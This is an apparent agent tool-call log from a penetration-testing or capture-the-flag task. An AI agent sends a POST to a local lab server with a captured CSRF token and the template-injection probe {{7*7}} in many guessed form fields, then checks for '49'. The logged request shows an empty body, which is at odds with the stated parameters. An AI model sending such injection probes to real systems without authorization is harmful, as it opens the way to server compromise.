# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: post_home_with_csrf_ssti
- **Call ID**: 3IxMBvirTu3hYQpXuDTRIM8ZBdk

## Parameters

Parameter generation took **23.43s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "https": "auto",
    "keyword": "49",
    "method": "POST",
    "redirect-times": 0,
    "regexp-match": "49|Hello|\\{\\{|\\}\\}",
    "show-request": "yes",
    "timeout": 10,
    "url": "http://127.0.0.1:32831/"
  },
  "identifier": "post_home_with_csrf_ssti",
  "call_expectations": "~3s, success when response contains literal 49 (template evaluation); 403 means CSRF failed (need exact token from saved file); 200 without 49 means POST / does not process params through template"
}

<|TOOL_PARAM_headers_4QzOZ|>
Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
X-CSRFToken: AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
Referer: http://127.0.0.1:32831/
<|TOOL_PARAM_headers_END_4QzOZ|>

<|TOOL_PARAM_post-params_4QzOZ|>
csrfmiddlewaretoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa&name={{7*7}}&email={{7*7}}&query={{7*7}}&search={{7*7}}&greeting={{7*7}}&message={{7*7}}&q={{7*7}}&user={{7*7}}&username={{7*7}}&welcome={{7*7}}&js={{7*7}}
<|TOOL_PARAM_post-params_END_4QzOZ|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
    X-CSRFToken: AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
    Referer: http://127.0.0.1:32831/
https: auto
keyword: "49"
method: POST
redirect-times: 0
regexp-match: 49|Hello|\{\{|\}\}
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32831/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/)
[info] request packet (323 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 0
Cookie: csrftoken=AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
X-CSRFToken: AJGXuIdR2ouVg0DrXb1YnrDvQBsS6EVa
Referer: http://127.0.0.1:32831/


[info] remote 127.0.0.1:32831 is open
[info] dns: 108ns, connect: 246.769µs, server: 5.361974ms, total: 6.291657ms
[info] response: HTTP/1.1 200 OK (body size: 5013)
[info] request packet [size:323] saved to /home/djx/yakit-projects/temp/http-request-3353840046.txt
[info] response packet [size:5310] saved to /home/djx/yakit-projects/temp/http-response-4187149213.txt
[info] response packet too large (5310 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: 49
[info] searching regexp pattern: 49|Hello|\{\{|\}\}
``````````

## STDERR

(empty)
